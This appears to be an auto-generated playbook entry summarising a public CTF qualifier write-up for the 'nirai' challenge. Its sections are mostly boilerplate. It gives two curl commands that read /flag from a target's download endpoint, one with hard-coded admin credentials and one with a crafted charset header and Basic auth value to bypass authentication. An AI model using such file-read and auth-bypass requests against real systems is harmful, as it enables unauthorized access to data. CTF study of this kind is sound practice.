# nirai exploits

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3E57E1DFFD342109`
> Repository: Nautilus-Institute/quals-2024
> Original path: nirai/EXPLOITS.md
> Source: https://github.com/Nautilus-Institute/quals-2024/blob/5e15c5e1a2cb100f86c22e759536327e23af5bf8/nirai/EXPLOITS.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Quals 2024
**Difficulty:** 

## Description

Public quals 2024 write-up for nirai exploits.

## Concept

Public quals 2024 write-up for nirai exploits.

## Objective

Reproduce the documented solution for nirai exploits and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

curl, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
curl http://{target_ip}:8000/download?file=/flag -u "nirai_admin:G27E3FCGFGE5D37DC3G78733:FE69G37" -v
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
curl http://{target_ip}:8000/download?file=/flag -H "Accept-Charset: ISO-2022-CN-EXT" -H "Authorization: Basic 47S9IOO0vSDjtL0g47S9IDphYmNkZWZnaA=="
```

## Source

- Repository: `Nautilus-Institute/quals-2024`
- Path: `nirai/EXPLOITS.md`
- Commit: `5e15c5e1a2cb100f86c22e759536327e23af5bf8`
- URL: https://github.com/Nautilus-Institute/quals-2024/blob/5e15c5e1a2cb100f86c22e759536327e23af5bf8/nirai/EXPLOITS.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
